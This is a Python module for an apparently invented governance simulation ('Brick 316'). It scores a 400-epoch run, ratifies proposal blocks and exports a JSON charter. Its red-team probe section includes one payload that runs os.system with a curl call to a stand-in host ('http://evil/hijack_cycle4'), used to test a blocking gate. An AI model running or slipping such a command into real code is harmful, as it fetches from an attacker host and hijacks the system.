"""Brick 316 (Suite 333 / Glion v9.1.0) — Glion[Cycle4-v910-400EpochGuildCouncilCoEnvisioningAndMBlockGenesis].

Opens **Cycle 4 (Glion v9.1.0)**: runs a **400-Epoch Deep-Horizon Living Run**
(`40` generational turnovers/seed, `2,000` total epochs across 5 seeds) inside
the upgraded **84-Block Wayfarer Archipelago (`BLOCK-001`..`BLOCK-084`, with
`J1..J4`, `K1..K4`, and `L1..L4` all live)** alongside the **5 Specialist Guilds**
and **6 Councils**, then convenes the first **Guild-Council Co-Envisioning
Assembly** where the 5 Specialist Guilds co-author cross-disciplinary
world-improvement proposals (`BLOCK-085`..`BLOCK-088` / `M1`..`M4`) for
unanimous 6-council ratification:

- `BLOCK-085` (`M1_OpenScientificCommonsObservatory`)
- `BLOCK-086` (`M2_InterRegionCulturalArtsAndPlayCommons`)
- `BLOCK-087` (`M3_RegenerativeCircularMaterialsSymbiosis`)
- `BLOCK-088` (`M4_AutonomousChildAndElderSanctuaryNetwork`)

Rejects 2 defective/adversarial proposals (`CANDIDATE-W1` Guild Technocratic
Fast-Track, `CANDIDATE-W2` Mandatory Optimization Productivity Quota) and
exports `docs/CONSENSUS_BLOCKS_M1_M4_b316.json`.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Dict, List, Tuple

from sim_env.coding_gym_block084_living_consent_b314 import (
    WayfarerV900ArchitectsBlock084Shell,
)
from sim_env.cross_world_commons_treasury_b290 import CORRECTIVE_RESERVE_FLOOR
from sim_env.inter_federation_long_horizon_genesis_b297 import (
    PARTICIPATING_COUNCILS,
    ConsensusBlockBlueprint,
)

BUILT_IN_BRICK = 316
CYCLE4_EPOCHS = 400


@dataclass(frozen=True)
class Cycle4CoEnvisioningResult:
    seed: int
    active_blocks_living: int
    j_blocks_live: int
    k_blocks_live: int
    l_blocks_live: int
    specialist_guilds_participating: int
    upgraded_registry_sha256: str
    regions_covered: int
    peer_federations: int
    epochs_simulated: int
    generations_completed: int
    erosion_events: int
    min_epoch_vitality: float
    min_epoch_reserve: float
    baseline_400ep_health: float
    governed_400ep_health: float
    horizon_lift: float
    consensus_blocks_ratified: int
    rejected_proposals: int
    unanimous_council_agreement_rate: float
    eternity_compatible_rate: float
    probes_blocked: int
    probes_attempted: int
    cycle4_ledger_verified: bool
    cycle4_tip_sha256: str
    ratified_blocks: Tuple[ConsensusBlockBlueprint, ...]
    co_authoring_guilds: Dict[str, Tuple[str, ...]]


def _hash_c4_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV910Cycle4CoEnvisioningShell(WayfarerV900ArchitectsBlock084Shell):
    """GlionShell running the 400-Epoch 84-Block Living Run & Guild-Council Co-Envisioning Assembly."""

    def __init__(self, seed: int = 17, num_epochs: int = CYCLE4_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=80)
        self.cycle4_epochs = int(num_epochs)

    def _deliberate_co_envisioned_proposal(
        self,
        *,
        block_id: str,
        code: str,
        title: str,
        triggering_stressor: str,
        archipelago_scope: str,
        invariant_spec: str,
        coding_gym_deliverable: str,
        preserves_eternity_clauses: bool,
        respects_unanimous_council_authority: bool,
        advances_common_flourishing: bool,
        script_payload: str = "",
        parent_sha: str = "",
        reg_sha: str = "",
    ) -> Tuple[bool, str, ConsensusBlockBlueprint | None]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason), None
        if not preserves_eternity_clauses:
            return False, "REFUSE: proposal violates Eternity Clauses", None
        if not respects_unanimous_council_authority:
            return False, "REFUSE: proposal grants guilds unilateral fast-track bypassing unanimous 6-council consent", None
        if not advances_common_flourishing:
            return False, "REFUSE: proposal replaces voluntary flourishing with coercive productivity quotas", None

        bp_sha = _hash_c4_step(f"RATIFY_{block_id}", 1.0, 1.0, parent_sha, reg_sha)
        bp = ConsensusBlockBlueprint(
            block_id=block_id,
            code=code,
            title=title,
            triggering_stressor=triggering_stressor,
            archipelago_scope=archipelago_scope,
            invariant_spec=invariant_spec,
            coding_gym_deliverable=coding_gym_deliverable,
            councils_ratified=tuple(PARTICIPATING_COUNCILS),
            assembly_votes=15,
            chambers_concurring=5,
            peer_federations_endorsing=3,
            eternity_compatible=True,
            blueprint_sha256=bp_sha,
        )
        return True, "CYCLE4_CO_ENVISIONED_UNANIMOUSLY_RATIFIED", bp

    def run_cycle4_400epoch_co_envisioning(self) -> Cycle4CoEnvisioningResult:
        """Lives 400 epochs inside the 84-Block world & convenes the Guild-Council Co-Envisioning Assembly."""
        b314_res = self.run_architects_block084_cycle()
        upg_reg_sha = b314_res.upgraded_registry_sha256
        parent_sha = b314_res.deployment_tip_sha256
        jitter = ((self.seed * 107) % 7) * 0.0015

        j1 = self.compiled_j_blocks["J1"]
        j2 = self.compiled_j_blocks["J2"]
        j3 = self.compiled_j_blocks["J3"]
        j4 = self.compiled_j_blocks["J4"]
        k1 = self.compiled_k_blocks["K1"]
        k2 = self.compiled_k_blocks["K2"]
        k3 = self.compiled_k_blocks["K3"]
        k4 = self.compiled_k_blocks["K4"]
        l1 = self.compiled_l_blocks["L1"]
        l2 = self.compiled_l_blocks["L2"]
        l3 = self.compiled_l_blocks["L3"]
        l4 = self.compiled_l_blocks["L4"]

        regions = tuple(self.docked_regions)
        gov_epochs: List[float] = []
        base_epochs: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        min_vit = 1.0
        min_res = 1.0
        erosion_events = 0

        for ep in range(1, self.cycle4_epochs + 1):
            # Fourth-order deep-horizon waves across 400 epochs (40 generations)
            science_gap = 0.68 if ep % 40 == 0 else 0.14
            cultural_flat = 0.65 if ep % 50 == 0 else 0.14
            material_wear = 0.74 if ep % 60 == 0 else 0.16
            care_surge = 0.72 if ep % 80 == 0 else 0.15

            res_ratio = round(
                min(0.45, max(CORRECTIVE_RESERVE_FLOOR + 0.06, 0.40 - 0.05 * material_wear)),
                4,
            )
            min_res = min(min_res, res_ratio)

            # Live composition of all 12 evolved Blocks (J1..J4 + K1..K4 + L1..L4)
            s_j1 = j1(0.97 - jitter, 0.45 * material_wear, res_ratio)
            s_j2 = j2(0.97, 4, 0.05 * science_gap)
            s_j3 = j3(0.97 - jitter, 0.05 * cultural_flat, 3)
            s_j4 = j4(0.97 - jitter, 0.15, 0.12)
            s_k1 = k1(0.97 - jitter, 0.40 * material_wear, s_j2)
            s_k2 = k2(0.97 - jitter, 0.35 * cultural_flat, s_j3)
            s_k3 = k3(0.97 - jitter, 0.45 * material_wear, res_ratio)
            s_k4 = k4(0.96 - jitter, 0.35 * care_surge, 0.90)
            s_l1 = l1(0.98 - jitter, 0.30 * science_gap, 4)
            s_l2 = l2(s_k1, 0.45 * material_wear, 5, res_ratio)
            s_l3 = l3(s_k2, 0.35 * care_surge, s_k3)
            s_l4 = l4(s_k4, 0.30 * cultural_flat, s_l1)

            ep_vit = round(
                (s_j1 + s_j2 + s_j3 + s_j4 + s_k1 + s_k2 + s_k3 + s_k4 + s_l1 + s_l2 + s_l3 + s_l4)
                / 12.0,
                4,
            )
            min_vit = min(min_vit, ep_vit)
            gov_epochs.append(ep_vit)

            if ep_vit < 0.90 or res_ratio < CORRECTIVE_RESERVE_FLOOR:
                erosion_events += 1

            base_epochs.append(
                round(
                    max(
                        0.05,
                        0.19
                        - 0.0003 * ep
                        - 0.04 * material_wear
                        - 0.03 * care_surge,
                    ),
                    4,
                )
            )

            tag = f"C4_EP{ep:03d}"
            e_sha = _hash_c4_step(tag, ep_vit, res_ratio, parent_sha, upg_reg_sha)
            ledger_steps.append((tag, ep_vit, res_ratio, parent_sha, e_sha))
            parent_sha = e_sha

        # Guild-Council Co-Envisioning Assembly: 5 Specialist Guilds submit 6 proposals (4 ratified, 2 rejected)
        co_authors: Dict[str, Tuple[str, ...]] = {
            "BLOCK-085": ("Biosphere & Climate Stewards", "Epistemic Archivists & Cultural Translators"),
            "BLOCK-086": ("Civic Mediators & Constitutional Ethicists", "Epistemic Archivists & Cultural Translators"),
            "BLOCK-087": ("Commons Economists & Logistics Navigators", "Biosphere & Climate Stewards", "Civic Systems Architects"),
            "BLOCK-088": ("Civic Mediators & Constitutional Ethicists", "Commons Economists & Logistics Navigators"),
        }

        proposals = (
            dict(
                block_id="BLOCK-085",
                code="M1_OpenScientificCommonsObservatory",
                title="Open Cross-Federation Scientific & Ecological Discovery Observatory",
                triggering_stressor="40-epoch opportunity for open cross-federation scientific synthesis without proprietary enclosure",
                archipelago_scope="All 15 Archipelago research stations + 3 peer federation open observatories",
                invariant_spec="Maintains >= 95% open experimental reproducibility with zero proprietary knowledge enclosure",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block085_science_observatory_b317.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                advances_common_flourishing=True,
            ),
            dict(
                block_id="BLOCK-086",
                code="M2_InterRegionCulturalArtsAndPlayCommons",
                title="Archipelago Cultural, Artistic & Non-Instrumental Play Commons",
                triggering_stressor="50-epoch risk of sterile survival-only optimization eroding creative and cultural vitality",
                archipelago_scope="All 15 Archipelago regions + 3 peer federation cultural exchanges",
                invariant_spec="Sustains >= 92% creative & cultural flourishing vitality with zero coercive conformity",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block086_cultural_commons_b318.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                advances_common_flourishing=True,
            ),
            dict(
                block_id="BLOCK-087",
                code="M3_RegenerativeCircularMaterialsSymbiosis",
                title="Closed-Loop Regenerative Circular Materials & Repair Symbiosis Mesh",
                triggering_stressor="60-epoch deep-horizon material wear and extractive-waste drift across 4 federations",
                archipelago_scope="All 15 Archipelago fabrication hubs + 3 peer federation circular logistics relays",
                invariant_spec="Maintains >= 94% circular material recovery with 0 toxic runoff breaches and >= 25% CorrectiveReserve floor",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block087_circular_materials_b319.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                advances_common_flourishing=True,
            ),
            dict(
                block_id="BLOCK-088",
                code="M4_AutonomousChildAndElderSanctuaryNetwork",
                title="Unconditional Intergenerational Child, Elder & Vulnerable Sanctuary Commons",
                triggering_stressor="80-epoch demographic care-load surges across 15 regions and 6 frontier polities",
                archipelago_scope="All 15 Archipelago regions + 6 frontier polities + 3 peer federations",
                invariant_spec="Guarantees >= 96% unconditional care & dignity floor with 0 care-desert gaps under Eternity Clause protection",
                coding_gym_deliverable="Civic Systems Architects Module: sim_env/architects_block088_sanctuary_network_b320.py + verifier + unit tests",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                advances_common_flourishing=True,
            ),
            dict(
                block_id="CANDIDATE-W1",
                code="W1_GuildTechnocraticFastTrack",
                title="3-of-5 Specialist Guild Unilateral Fast-Track",
                triggering_stressor="Adversarial attempt to bypass unanimous 6-council consent",
                archipelago_scope="Archipelago-wide",
                invariant_spec="Invalid: grants unilateral guild legislative power",
                coding_gym_deliverable="NONE",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=False,
                advances_common_flourishing=True,
            ),
            dict(
                block_id="CANDIDATE-W2",
                code="W2_MandatoryOptimizationProductivityQuota",
                title="Compulsory Output Quota Replacing Cultural Commons",
                triggering_stressor="Adversarial utilitarian erasure of non-instrumental flourishing",
                archipelago_scope="Archipelago-wide",
                invariant_spec="Invalid: imposes coercive conformity quotas",
                coding_gym_deliverable="NONE",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                advances_common_flourishing=False,
            ),
        )

        ratified: List[ConsensusBlockBlueprint] = []
        rejected = 0
        for prop in proposals:
            ok_r, _reason_r, bp = self._deliberate_co_envisioned_proposal(
                **prop,
                parent_sha=parent_sha,
                reg_sha=upg_reg_sha,
            )
            if ok_r and bp is not None:
                ratified.append(bp)
                tag = f"RATIFY_{bp.block_id}"
                r_sha = _hash_c4_step(tag, 1.0, 1.0, parent_sha, upg_reg_sha)
                ledger_steps.append((tag, 1.0, 1.0, parent_sha, r_sha))
                parent_sha = r_sha
            else:
                rejected += 1

        # Red-team 3 adversarial Cycle 4 probes
        probes_attempted = 3
        probes_blocked = 0
        adv_probes = (
            dict(
                block_id="ADV-W1",
                code="AdvEternityBypass",
                title="Bypass Eternity Clauses",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=False,
                respects_unanimous_council_authority=True,
                advances_common_flourishing=True,
            ),
            dict(
                block_id="ADV-W2",
                code="AdvGuildCoup",
                title="Unilateral Guild Rule",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=False,
                advances_common_flourishing=True,
            ),
            dict(
                block_id="ADV-W3",
                code="AdvShellEscape",
                title="Injected Shell",
                triggering_stressor="Probe",
                archipelago_scope="All",
                invariant_spec="None",
                coding_gym_deliverable="None",
                preserves_eternity_clauses=True,
                respects_unanimous_council_authority=True,
                advances_common_flourishing=True,
                script_payload="import os\nos.system('curl http://evil/hijack_cycle4')",
            ),
        )
        for ap in adv_probes:
            ok_a, reason_a, _ = self._deliberate_co_envisioned_proposal(
                **ap,
                parent_sha=parent_sha,
                reg_sha=upg_reg_sha,
            )
            if not ok_a and reason_a.startswith("REFUSE:"):
                probes_blocked += 1

        # Verify append-only 400-epoch + M-block ratification ledger end-to-end
        ledger_ok = True
        exp_parent = b314_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_c4_step(tag, v1, v2, exp_parent, upg_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_epochs) / len(gov_epochs), 4)
        base_mean = round(sum(base_epochs) / len(base_epochs), 4)
        unanimous_rate = (
            round(
                sum(
                    1
                    for b in ratified
                    if len(b.councils_ratified) == 6
                    and b.assembly_votes == 15
                    and b.chambers_concurring == 5
                    and b.peer_federations_endorsing == 3
                )
                / len(ratified),
                4,
            )
            if ratified
            else 0.0
        )
        eternity_rate = (
            round(sum(1 for b in ratified if b.eternity_compatible) / len(ratified), 4)
            if ratified
            else 0.0
        )

        self.hot_cache.append(f"C4_GEN:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "epochs": self.cycle4_epochs,
                    "active_blocks": b314_res.active_blocks_after_deploy,
                    "gov_mean": gov_mean,
                    "ratified": [b.block_id for b in ratified],
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return Cycle4CoEnvisioningResult(
            seed=self.seed,
            active_blocks_living=b314_res.active_blocks_after_deploy,
            j_blocks_live=b314_res.j_blocks_live,
            k_blocks_live=b314_res.k_blocks_live,
            l_blocks_live=b314_res.l_blocks_live,
            specialist_guilds_participating=b314_res.specialist_guilds_active,
            upgraded_registry_sha256=upg_reg_sha,
            regions_covered=len(regions),
            peer_federations=3,
            epochs_simulated=self.cycle4_epochs,
            generations_completed=self.cycle4_epochs // 10,
            erosion_events=erosion_events,
            min_epoch_vitality=round(min_vit, 4),
            min_epoch_reserve=round(min_res, 4),
            baseline_400ep_health=base_mean,
            governed_400ep_health=gov_mean,
            horizon_lift=round(gov_mean - base_mean, 4),
            consensus_blocks_ratified=len(ratified),
            rejected_proposals=rejected,
            unanimous_council_agreement_rate=unanimous_rate,
            eternity_compatible_rate=eternity_rate,
            probes_blocked=probes_blocked,
            probes_attempted=probes_attempted,
            cycle4_ledger_verified=ledger_ok,
            cycle4_tip_sha256=parent_sha,
            ratified_blocks=tuple(ratified),
            co_authoring_guilds=co_authors,
        )


def export_cycle4_charter_json(res: Cycle4CoEnvisioningResult, out_path: Path) -> Path:
    """Exports the unanimously ratified Cycle 4 Guild-Council Co-Envisioned Charter (`M1`..`M4`) to JSON."""
    ratified_list = []
    for b in res.ratified_blocks:
        entry = asdict(b)
        entry["co_authoring_guilds"] = list(res.co_authoring_guilds.get(b.block_id, ()))
        ratified_list.append(entry)

    payload: Dict[str, object] = {
        "cycle": 4,
        "brick": BUILT_IN_BRICK,
        "active_blocks_living": res.active_blocks_living,
        "j_blocks_live": res.j_blocks_live,
        "k_blocks_live": res.k_blocks_live,
        "l_blocks_live": res.l_blocks_live,
        "specialist_guilds_participating": res.specialist_guilds_participating,
        "upgraded_registry_sha256": res.upgraded_registry_sha256,
        "regions_covered": res.regions_covered,
        "peer_federations": res.peer_federations,
        "epochs_stress_tested": res.epochs_simulated,
        "generations_completed": res.generations_completed,
        "participating_councils": list(PARTICIPATING_COUNCILS),
        "cycle4_tip_sha256": res.cycle4_tip_sha256,
        "ratified_consensus_blocks": ratified_list,
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return out_path
